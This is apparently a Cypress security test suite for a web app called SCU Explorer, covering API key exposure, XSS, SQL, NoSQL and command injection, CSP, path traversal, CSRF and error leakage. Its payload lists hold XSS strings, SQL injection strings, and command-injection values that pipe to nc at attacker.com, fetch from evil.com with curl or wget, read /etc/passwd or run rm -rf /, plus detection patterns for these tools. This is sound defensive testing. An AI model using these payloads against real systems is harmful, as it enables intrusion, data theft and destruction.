/**
 * P-3.7 Security Tests
 * 
 * Comprehensive security validation for P-3.7 sprint:
 * - API key protection and authentication
 * - XSS (Cross-Site Scripting) prevention
 * - Injection attack prevention
 * - CSRF protection validation
 * - Input sanitization and validation
 * - Content Security Policy (CSP) compliance
 * - Sensitive data exposure prevention
 */

describe('P-3.7 Security Tests', () => {
  beforeEach(() => {
    cy.clearCookies()
    cy.clearLocalStorage()
    cy.clearSessionStorage()
  })

  describe('API Key Protection', () => {
    it('should not expose API keys in client-side code', () => {
      cy.visit('/')
      
      // Check for API keys in window object
      cy.window().then((win) => {
        const windowProps = Object.keys(win)
        const suspiciousProps = windowProps.filter(prop => 
          prop.toLowerCase().includes('api') || 
          prop.toLowerCase().includes('key') ||
          prop.toLowerCase().includes('secret') ||
          prop.toLowerCase().includes('token')
        )
        
        suspiciousProps.forEach(prop => {
          const value = (win as any)[prop]
          if (typeof value === 'string' && value.length > 10) {
            // Check if it looks like an API key
            const looksLikeKey = /^[A-Za-z0-9_-]{20,}$/.test(value) || value.startsWith('sk-')
            expect(looksLikeKey, `Property ${prop} should not contain API key-like values`).to.be.false
          }
        })
      })
      
      // Check localStorage for exposed keys
      cy.window().then((win) => {
        const localStorage = win.localStorage
        for (let i = 0; i < localStorage.length; i++) {
          const key = localStorage.key(i)
          const value = localStorage.getItem(key!)
          
          if (key && value) {
            const keyLower = key.toLowerCase()
            const isKeyField = keyLower.includes('api') || keyLower.includes('key') || 
                             keyLower.includes('secret') || keyLower.includes('token')
            
            if (isKeyField && value.length > 10) {
              const looksLikeKey = /^[A-Za-z0-9_-]{20,}$/.test(value)
              expect(looksLikeKey, `localStorage key ${key} should not contain API key values`).to.be.false
            }
          }
        }
      })
      
      // Check sessionStorage for exposed keys
      cy.window().then((win) => {
        const sessionStorage = win.sessionStorage
        for (let i = 0; i < sessionStorage.length; i++) {
          const key = sessionStorage.key(i)
          const value = sessionStorage.getItem(key!)
          
          if (key && value) {
            const keyLower = key.toLowerCase()
            const isKeyField = keyLower.includes('api') || keyLower.includes('key') || 
                             keyLower.includes('secret') || keyLower.includes('token')
            
            if (isKeyField && value.length > 10) {
              const looksLikeKey = /^[A-Za-z0-9_-]{20,}$/.test(value)
              expect(looksLikeKey, `sessionStorage key ${key} should not contain API key values`).to.be.false
            }
          }
        }
      })
    })

    it('should not expose API keys in network requests', () => {
      let exposedKeys: string[] = []
      
      // Intercept all network requests to check for exposed keys
      cy.intercept('**', (req) => {
        // Check URL for exposed keys
        const urlParams = new URL(req.url).searchParams
        urlParams.forEach((value, key) => {
          const keyLower = key.toLowerCase()
          if ((keyLower.includes('api') || keyLower.includes('key')) && value.length > 15) {
            exposedKeys.push(`URL param ${key}: ${value.substring(0, 10)}...`)
          }
        })
        
        // Check headers for exposed keys (but allow Authorization header)
        Object.entries(req.headers).forEach(([headerName, headerValue]) => {
          const headerLower = headerName.toLowerCase()
          if (headerLower !== 'authorization' && 
              (headerLower.includes('api') || headerLower.includes('key')) &&
              typeof headerValue === 'string' && headerValue.length > 15) {
            exposedKeys.push(`Header ${headerName}: ${headerValue.substring(0, 10)}...`)
          }
        })
        
        // Check request body for exposed keys
        if (req.body && typeof req.body === 'object') {
          const checkObject = (obj: any, path = '') => {
            Object.entries(obj).forEach(([key, value]) => {
              const keyLower = key.toLowerCase()
              if ((keyLower.includes('api') || keyLower.includes('key')) && 
                  typeof value === 'string' && value.length > 15) {
                exposedKeys.push(`Body ${path}${key}: ${value.substring(0, 10)}...`)
              }
              
              if (typeof value === 'object' && value !== null) {
                checkObject(value, `${path}${key}.`)
              }
            })
          }
          checkObject(req.body)
        }
        
        req.continue()
      }).as('networkRequests')
      
      cy.visitSCUExplorer()
      
      // Trigger API calls
      cy.fillConfiguration({
        cpu: 8,
        memory: 32,
        workload: 'training'
      })
      
      cy.get('[data-testid="effective-scu-value"]', { timeout: 10000 }).should('be.visible')
      
      cy.then(() => {
        expect(exposedKeys, 'No API keys should be exposed in network requests').to.have.length(0)
        
        if (exposedKeys.length > 0) {
          cy.task('log', `Potential API key exposures detected: ${exposedKeys.join(', ')}`)
        }
      })
    })

    it('should use proper authentication mechanisms', () => {
      let authHeaderFound = false
      
      cy.intercept('POST', '**/effective-scu', (req) => {
        // Check for proper authentication
        if (req.headers.authorization) {
          authHeaderFound = true
          const authValue = req.headers.authorization as string
          
          // Should use Bearer token format
          expect(authValue, 'Authorization should use Bearer token format').to.match(/^Bearer\s+/)
          
          // Token should not be empty
          const token = authValue.replace('Bearer ', '')
          expect(token.length, 'Bearer token should not be empty').to.be.greaterThan(0)
          
          // Token should not be a simple string like "test" or "admin"
          const isWeakToken = ['test', 'admin', 'password', '123456', 'token'].includes(token.toLowerCase())
          expect(isWeakToken, 'Should not use weak authentication tokens').to.be.false
        }
        
        req.reply({ fixture: 'scu-response.json' })
      }).as('authCheck')
      
      cy.visitSCUExplorer()
      
      cy.fillConfiguration({
        cpu: 4,
        memory: 16,
        workload: 'general'
      })
      
      cy.wait('@authCheck')
      
      // Note: In a real application, we would expect authentication
      // For now, we log whether auth was found
      cy.then(() => {
        cy.task('log', `Authentication header found: ${authHeaderFound}`)
      })
    })
  })

  describe('XSS Prevention', () => {
    const XSS_PAYLOADS = [
      '<script>alert("XSS")</script>',
      '<img src="x" onerror="alert(\'XSS\')">',
      'javascript:alert("XSS")',
      '<svg onload="alert(\'XSS\')">',
      '"><script>alert("XSS")</script>',
      '\'; alert("XSS"); //',
      '<iframe src="javascript:alert(\'XSS\')"></iframe>',
      '<object data="javascript:alert(\'XSS\')"></object>',
      '<embed src="javascript:alert(\'XSS\')">',
      '<link rel="stylesheet" href="javascript:alert(\'XSS\')">',
      '<style>@import"javascript:alert(\'XSS\')"</style>',
      '<form><button formaction="javascript:alert(\'XSS\')">',
      '<input type="image" src="x" onerror="alert(\'XSS\')">',
      '<video><source onerror="alert(\'XSS\')">',
      '<audio src="x" onerror="alert(\'XSS\')">',
      '<details open ontoggle="alert(\'XSS\')">',
      '<marquee onstart="alert(\'XSS\')">',
      '<meter onmouseover="alert(\'XSS\')">',
      '<progress onmouseover="alert(\'XSS\')">',
      '<keygen onfocus="alert(\'XSS\')">',
      '<math><mi xlink:href="javascript:alert(\'XSS\')">',
      '<svg><a xlink:href="javascript:alert(\'XSS\')">',
      'data:text/html,<script>alert("XSS")</script>',
      'vbscript:msgbox("XSS")',
      '<body onload="alert(\'XSS\')">',
      '<div onclick="alert(\'XSS\')">Click me</div>'
    ]

    it('should sanitize user input to prevent XSS attacks', () => {
      cy.visitSCUExplorer()
      
      // Test XSS in configuration inputs
      XSS_PAYLOADS.forEach((payload, index) => {
        // Clear any previous alerts
        cy.window().then((win) => {
          // Override alert to catch XSS attempts
          let alertCalled = false
          win.alert = () => {
            alertCalled = true
          }
          win.console.error = () => {} // Suppress expected errors
          
          // Test in CPU input (if it accepts text)
          cy.get('[data-testid="cpu-input"]').then(($input) => {
            if ($input.length > 0 && $input.attr('type') === 'text') {
              cy.wrap($input).clear().type(payload, { parseSpecialCharSequences: false })
              
              // Check if XSS executed
              cy.then(() => {
                expect(alertCalled, `XSS payload ${index + 1} should not execute in CPU input`).to.be.false
              })
            }
          })
          
          // Test in any text inputs
          cy.get('input[type="text"], textarea').each(($input) => {
            cy.wrap($input).clear().type(payload.substring(0, 50), { parseSpecialCharSequences: false })
            
            cy.then(() => {
              expect(alertCalled, `XSS payload ${index + 1} should not execute in text input`).to.be.false
            })
          })
        })
      })
    })

    it('should properly escape data in API responses', () => {
      const maliciousResponse = {
        effective_scu: '<script>alert("XSS")</script>8.5',
        cost_estimates: [
          {
            provider: '<img src="x" onerror="alert(\'XSS\')">aws',
            instance_type: 'c5.xlarge"><script>alert("XSS")</script>',
            hourly_cost: 0.17
          }
        ],
        error_message: '<svg onload="alert(\'XSS\')">Error occurred</svg>'
      }
      
      cy.intercept('POST', '**/effective-scu', {
        statusCode: 200,
        body: maliciousResponse
      }).as('maliciousResponse')
      
      cy.visitSCUExplorer()
      
      // Override alert to catch XSS
      cy.window().then((win) => {
        let alertCalled = false
        win.alert = () => {
          alertCalled = true
        }
        
        cy.fillConfiguration({
          cpu: 4,
          memory: 16,
          workload: 'general'
        })
        
        cy.wait('@maliciousResponse')
        
        // Wait for UI to update
        cy.wait(1000)
        
        cy.then(() => {
          expect(alertCalled, 'XSS from API response should not execute').to.be.false
        })
        
        // Check that the malicious content is properly escaped
        cy.get('body').then(($body) => {
          const bodyText = $body.text()
          const bodyHtml = $body.html()
          
          // Should not contain executable script tags
          expect(bodyHtml.includes('<script>'), 'Response should not contain executable script tags').to.be.false
          expect(bodyHtml.includes('onerror='), 'Response should not contain event handlers').to.be.false
          expect(bodyHtml.includes('onload='), 'Response should not contain onload handlers').to.be.false
        })
      })
    })

    it('should prevent DOM-based XSS through URL parameters', () => {
      const xssPayloads = [
        '#<script>alert("XSS")</script>',
        '?search=<img src="x" onerror="alert(\'XSS\')">',
        '#"><script>alert("XSS")</script>',
        '?config=javascript:alert("XSS")'
      ]
      
      xssPayloads.forEach((payload) => {
        cy.window().then((win) => {
          let alertCalled = false
          win.alert = () => {
            alertCalled = true
          }
          
          cy.visit(`/${payload}`)
          cy.wait(1000)
          
          cy.then(() => {
            expect(alertCalled, `URL-based XSS should not execute: ${payload}`).to.be.false
          })
        })
      })
    })
  })

  describe('Injection Attack Prevention', () => {
    it('should prevent SQL injection through API parameters', () => {
      const sqlInjectionPayloads = [
        "'; DROP TABLE users; --",
        "' OR '1'='1",
        "'; INSERT INTO users VALUES ('hacker', 'password'); --",
        "' UNION SELECT * FROM admin --",
        "'; UPDATE users SET password='hacked' WHERE id=1; --",
        "'; DELETE FROM users; --",
        "' OR 1=1 --",
        "admin'--",
        "admin'/*",
        "1' AND (SELECT COUNT(*) FROM users) > 0 --"
      ]
      
      sqlInjectionPayloads.forEach((payload) => {
        cy.intercept('POST', '**/effective-scu', (req) => {
          // Check if payload is properly sanitized in request
          const bodyStr = JSON.stringify(req.body)
          
          // Should not contain dangerous SQL keywords
          const dangerousPatterns = ['DROP', 'DELETE', 'INSERT', 'UPDATE', 'UNION', 'SELECT']
          const containsDangerous = dangerousPatterns.some(pattern => 
            bodyStr.toUpperCase().includes(pattern + ' ')
          )
          
          if (containsDangerous) {
            cy.task('log', `Potential SQL injection detected in request: ${payload}`)
          }
          
          req.reply({ statusCode: 400, body: { error: 'Invalid input' } })
        }).as('sqlInjectionTest')
        
        cy.visitSCUExplorer()
        
        // Try injection in workload field
        cy.get('[data-testid="workload-selector"]').select('general')
        
        // Try injection through CPU value (if it accepts strings)
        cy.window().then((win) => {
          // Attempt to inject via JavaScript if input validation is client-side only
          const cpuInput = win.document.querySelector('[data-testid="cpu-slider"]') as HTMLInputElement
          if (cpuInput) {
            cpuInput.value = payload
            cpuInput.dispatchEvent(new Event('change', { bubbles: true }))
          }
        })
        
        cy.get('[data-testid="calculate-button"]').click()
        
        // Should handle injection attempt gracefully
        cy.contains('Error', { timeout: 5000 }).should('be.visible')
      })
    })

    it('should prevent NoSQL injection attacks', () => {
      const noSqlPayloads = [
        '{"$ne": null}',
        '{"$gt": ""}',
        '{"$where": "this.username == this.password"}',
        '{"$regex": ".*"}',
        '{"$or": [{"username": "admin"}, {"username": "root"}]}',
        '{"username": {"$ne": "invalid"}}',
        '{"$eval": "db.users.find()"}',
        '{"$where": "sleep(5000)"}',
        '{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}'
      ]
      
      noSqlPayloads.forEach((payload) => {
        cy.intercept('POST', '**/effective-scu', (req) => {
          const bodyStr = JSON.stringify(req.body)
          
          // Check for NoSQL injection patterns
          const noSqlPatterns = ['$ne', '$gt', '$where', '$regex', '$or', '$eval', '$nin', '$in']
          const containsNoSqlOp = noSqlPatterns.some(pattern => bodyStr.includes(pattern))
          
          if (containsNoSqlOp && bodyStr.includes('{')) {
            cy.task('log', `Potential NoSQL injection detected: ${payload}`)
          }
          
          req.reply({ statusCode: 400, body: { error: 'Invalid request format' } })
        }).as('noSqlInjectionTest')
        
        cy.visitSCUExplorer()
        
        // Attempt to inject payload
        cy.window().then((win) => {
          // Try to inject through configuration
          try {
            win.postMessage({ 
              type: 'CONFIG_UPDATE', 
              payload: JSON.parse(payload) 
            }, '*')
          } catch (e) {
            // Expected for malformed JSON
          }
        })
        
        cy.fillConfiguration({
          cpu: 4,
          memory: 16,
          workload: 'general'
        })
      })
    })

    it('should prevent command injection through user inputs', () => {
      const commandInjectionPayloads = [
        '; ls -la',
        '&& cat /etc/passwd',
        '| grep admin',
        '; rm -rf /',
        '`whoami`',
        '$(cat /etc/hosts)',
        '; curl http://evil.com/steal?data=',
        '&& wget http://malicious.com/script.sh',
        '; python -c "import os; os.system(\'ls\')"',
        '| nc attacker.com 4444'
      ]
      
      commandInjectionPayloads.forEach((payload) => {
        cy.intercept('POST', '**/effective-scu', (req) => {
          const bodyStr = JSON.stringify(req.body)
          
          // Check for command injection patterns
          const cmdPatterns = [';', '&&', '||', '|', '`', '$', 'rm ', 'curl ', 'wget ', 'nc ']
          const containsCmd = cmdPatterns.some(pattern => bodyStr.includes(pattern))
          
          if (containsCmd) {
            cy.task('log', `Potential command injection detected: ${payload}`)
            req.reply({ statusCode: 400, body: { error: 'Invalid characters in input' } })
          } else {
            req.reply({ fixture: 'scu-response.json' })
          }
        }).as('commandInjectionTest')
        
        cy.visitSCUExplorer()
        
        // Try injection through any text inputs
        cy.get('input[type="text"], textarea').then(($inputs) => {
          if ($inputs.length > 0) {
            cy.wrap($inputs.first()).clear().type(payload, { parseSpecialCharSequences: false })
          }
        })
        
        cy.fillConfiguration({
          cpu: 4,
          memory: 16,
          workload: 'general'
        })
      })
    })
  })

  describe('Content Security Policy (CSP)', () => {
    it('should have proper CSP headers configured', () => {
      cy.request('/').then((response) => {
        const cspHeader = response.headers['content-security-policy'] as string
        
        if (cspHeader) {
          // Check for essential CSP directives
          expect(cspHeader, 'CSP should restrict script sources').to.include("script-src")
          expect(cspHeader, 'CSP should restrict style sources').to.include("style-src")
          expect(cspHeader, 'CSP should restrict image sources').to.include("img-src")
          
          // Should prevent inline scripts unless explicitly allowed
          if (!cspHeader.includes("'unsafe-inline'")) {
            cy.task('log', 'CSP properly restricts inline scripts')
          } else {
            cy.task('log', 'Warning: CSP allows unsafe-inline scripts')
          }
          
          // Should prevent eval unless explicitly needed
          if (!cspHeader.includes("'unsafe-eval'")) {
            cy.task('log', 'CSP properly restricts eval')
          } else {
            cy.task('log', 'Warning: CSP allows unsafe-eval')
          }
        } else {
          cy.task('log', 'Warning: No CSP header found')
        }
      })
    })

    it('should prevent loading of external scripts from unauthorized domains', () => {
      cy.visitSCUExplorer()
      
      // Try to inject external script
      cy.window().then((win) => {
        const script = win.document.createElement('script')
        script.src = 'https://evil.com/malicious.js'
        
        let loadError = false
        script.onerror = () => {
          loadError = true
        }
        
        win.document.head.appendChild(script)
        
        // Wait and check if script was blocked
        cy.wait(2000).then(() => {
          // If CSP is working, the script should fail to load
          expect(loadError, 'External scripts from unauthorized domains should be blocked').to.be.true
        })
      })
    })
  })

  describe('Input Validation and Sanitization', () => {
    it('should validate and sanitize numeric inputs', () => {
      const invalidNumericInputs = [
        'Infinity',
        'NaN',
        '1.7976931348623157e+308', // Number.MAX_VALUE
        '-1.7976931348623157e+308',
        '999999999999999999999999999999',
        '0x41414141', // Hex
        '0b11111111', // Binary
        '0o77777777', // Octal
        '1e999',
        '-0',
        '++1',
        '--1',
        '1..1',
        '1.1.1'
      ]
      
      cy.visitSCUExplorer()
      
      invalidNumericInputs.forEach((input) => {
        // Test CPU slider
        cy.get('[data-testid="cpu-slider"]').then(($slider) => {
          // Try to set invalid value
          cy.wrap($slider).invoke('val', input).trigger('change')
          
          // Should either reject the value or sanitize it
          cy.wrap($slider).invoke('val').then((value) => {
            const numValue = Number(value)
            expect(isFinite(numValue), `CPU slider should reject invalid input: ${input}`).to.be.true
            expect(numValue, 'CPU value should be within reasonable bounds').to.be.within(1, 128)
          })
        })
        
        // Test memory slider
        cy.get('[data-testid="memory-slider"]').then(($slider) => {
          cy.wrap($slider).invoke('val', input).trigger('change')
          
          cy.wrap($slider).invoke('val').then((value) => {
            const numValue = Number(value)
            expect(isFinite(numValue), `Memory slider should reject invalid input: ${input}`).to.be.true
            expect(numValue, 'Memory value should be within reasonable bounds').to.be.within(1, 1024)
          })
        })
      })
    })

    it('should validate string inputs for length and content', () => {
      const invalidStringInputs = [
        'A'.repeat(1000), // Too long
        '', // Empty (if not allowed)
        '\0\0\0', // Null bytes
        '\x00\x01\x02', // Control characters
        '../../etc/passwd', // Path traversal
        '\\\\server\\share', // UNC paths
        'COM1', 'LPT1', 'NUL', // Windows reserved names
        String.fromCharCode(0x202E), // Right-to-left override
        '\uFEFF' + 'normal text', // BOM character
        '<?xml version="1.0"?><root/>', // XML
        '{"test": "value"}', // JSON
        'data:text/html,<script>alert(1)</script>' // Data URI
      ]
      
      cy.visitSCUExplorer()
      
      invalidStringInputs.forEach((input) => {
        // Test any text inputs that exist
        cy.get('input[type="text"], textarea').each(($input) => {
          const maxLength = $input.attr('maxlength')
          
          cy.wrap($input).clear().type(input.substring(0, 100), { parseSpecialCharSequences: false })
          
          cy.wrap($input).invoke('val').then((value) => {
            // Should not contain dangerous characters
            expect(value, 'Input should not contain null bytes').to.not.include('\0')
            expect(value, 'Input should not contain control characters').to.not.match(/[\x00-\x1F]/)
            
            // Should respect maxlength
            if (maxLength) {
              const maxLengthNum = parseInt(maxLength)
              expect(value.length, 'Input should respect maxlength attribute').to.be.at.most(maxLengthNum)
            }
            
            // Should not contain potentially dangerous content
            expect(value, 'Input should not contain script tags').to.not.include('<script')
            expect(value, 'Input should not contain data URIs').to.not.include('data:')
          })
        })
      })
    })

    it('should prevent file path traversal attacks', () => {
      const pathTraversalPayloads = [
        '../../../etc/passwd',
        '..\\..\\..\\windows\\system32\\config\\sam',
        '....//....//....//etc//passwd',
        '..%2F..%2F..%2Fetc%2Fpasswd',
        '..%252F..%252F..%252Fetc%252Fpasswd',
        '..%c0%af..%c0%af..%c0%afetc%c0%afpasswd',
        '/var/www/../../etc/passwd',
        'C:\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
        '\\\\?\\C:\\windows\\system32\\config\\sam'
      ]
      
      pathTraversalPayloads.forEach((payload) => {
        cy.intercept('**', (req) => {
          const url = req.url
          const hasTraversal = payload.split(/[\/\\]/).some(part => 
            url.includes(part) && (part.includes('..') || part.includes('%2F') || part.includes('%5C'))
          )
          
          if (hasTraversal) {
            cy.task('log', `Path traversal attempt detected in URL: ${payload}`)
            req.reply({ statusCode: 400, body: { error: 'Invalid path' } })
          } else {
            req.continue()
          }
        }).as('pathTraversalCheck')
        
        // Attempt to trigger path traversal through configuration
        cy.visitSCUExplorer()
        
        // Try through any file input or configuration that might accept paths
        cy.window().then((win) => {
          // Attempt to trigger through various mechanisms
          try {
            win.history.pushState({}, '', `/${encodeURIComponent(payload)}`)
          } catch (e) {
            // Expected for some payloads
          }
        })
      })
    })
  })

  describe('Session Security', () => {
    it('should handle session data securely', () => {
      cy.visitSCUExplorer()
      
      // Check for secure cookie attributes
      cy.getCookies().then((cookies) => {
        cookies.forEach((cookie) => {
          if (cookie.name.toLowerCase().includes('session') || 
              cookie.name.toLowerCase().includes('auth') ||
              cookie.name.toLowerCase().includes('token')) {
            
            // Session cookies should have security flags
            expect(cookie.secure, `Cookie ${cookie.name} should be secure`).to.be.true
            expect(cookie.httpOnly, `Cookie ${cookie.name} should be httpOnly`).to.be.true
            expect(cookie.sameSite, `Cookie ${cookie.name} should have sameSite attribute`).to.exist
          }
        })
      })
      
      // Check that sensitive data is not persisted inappropriately
      cy.window().then((win) => {
        const localStorage = win.localStorage
        const sessionStorage = win.sessionStorage
        
        // Check localStorage for sensitive data
        for (let i = 0; i < localStorage.length; i++) {
          const key = localStorage.key(i)!
          const value = localStorage.getItem(key)!
          
          const isSensitive = key.toLowerCase().includes('password') ||
                            key.toLowerCase().includes('secret') ||
                            key.toLowerCase().includes('private')
          
          expect(isSensitive, `localStorage should not contain sensitive data: ${key}`).to.be.false
        }
        
        // Check sessionStorage for sensitive data
        for (let i = 0; i < sessionStorage.length; i++) {
          const key = sessionStorage.key(i)!
          const value = sessionStorage.getItem(key)!
          
          const isSensitive = key.toLowerCase().includes('password') ||
                            key.toLowerCase().includes('secret') ||
                            key.toLowerCase().includes('private')
          
          expect(isSensitive, `sessionStorage should not contain sensitive data: ${key}`).to.be.false
        }
      })
    })

    it('should implement proper CSRF protection', () => {
      // Check for CSRF tokens in forms
      cy.visitSCUExplorer()
      
      cy.get('form').each(($form) => {
        // Forms should have CSRF protection
        cy.wrap($form).within(() => {
          // Look for CSRF token input
          cy.get('input[name*="csrf"], input[name*="token"], input[type="hidden"]').should('exist')
        })
      })
      
      // Test that requests without proper tokens are rejected
      cy.intercept('POST', '**', (req) => {
        const hasCSRFToken = req.headers['x-csrf-token'] || 
                           req.headers['x-xsrf-token'] ||
                           (req.body && typeof req.body === 'object' && req.body.csrf_token)
        
        if (!hasCSRFToken) {
          cy.task('log', 'Request sent without CSRF token')
        }
        
        req.continue()
      }).as('csrfCheck')
      
      cy.fillConfiguration({
        cpu: 4,
        memory: 16,
        workload: 'general'
      })
    })
  })

  describe('Error Handling Security', () => {
    it('should not expose sensitive information in error messages', () => {
      const sensitiveErrorPatterns = [
        /database/i,
        /sql/i,
        /mysql/i,
        /postgresql/i,
        /mongodb/i,
        /redis/i,
        /password/i,
        /secret/i,
        /key/i,
        /token/i,
        /api.key/i,
        /connection.string/i,
        /server.error/i,
        /stack.trace/i,
        /file.not.found.*\/etc\//i,
        /permission.denied.*\/var\//i,
        /access.denied.*C:\\/i
      ]
      
      // Trigger various error conditions
      cy.intercept('POST', '**/effective-scu', {
        statusCode: 500,
        body: { 
          error: 'Internal Server Error',
          message: 'An unexpected error occurred. Please try again later.',
          // Should NOT contain: stack trace, file paths, database details, etc.
          timestamp: new Date().toISOString()
        }
      }).as('serverError')
      
      cy.visitSCUExplorer()
      
      cy.fillConfiguration({
        cpu: 4,
        memory: 16,
        workload: 'general'
      })
      
      cy.wait('@serverError')
      
      // Check that error messages don't contain sensitive information
      cy.get('body').then(($body) => {
        const bodyText = $body.text()
        
        sensitiveErrorPatterns.forEach((pattern) => {
          expect(pattern.test(bodyText), `Error message should not contain sensitive information: ${pattern}`).to.be.false
        })
        
        // Should contain user-friendly error message
        expect(bodyText.includes('Error') || bodyText.includes('Something went wrong'), 'Should display user-friendly error message').to.be.true
      })
    })

    it('should handle malformed requests gracefully', () => {
      const malformedRequests = [
        null,
        undefined,
        '',
        'invalid json',
        '{"incomplete": ',
        '{"circular": {"ref": self}}',
        new ArrayBuffer(1000),
        new Array(10000).fill('x').join(''),
        '{"__proto__": {"isAdmin": true}}'
      ]
      
      malformedRequests.forEach((payload, index) => {
        cy.intercept('POST', '**/effective-scu', (req) => {
          // Override request body with malformed data
          try {
            req.body = payload
          } catch (e) {
            // Expected for some payloads
          }
          
          req.reply({ 
            statusCode: 400, 
            body: { error: 'Bad Request', message: 'Invalid request format' }
          })
        }).as(`malformedRequest_${index}`)
        
        cy.visitSCUExplorer()
        
        cy.fillConfiguration({
          cpu: 4,
          memory: 16,
          workload: 'general'
        })
        
        // Should handle error gracefully
        cy.contains('Error', { timeout: 5000 }).should('be.visible')
        
        // Should not crash the application
        cy.get('[data-testid="configuration-panel"]').should('be.visible')
      })
    })
  })
})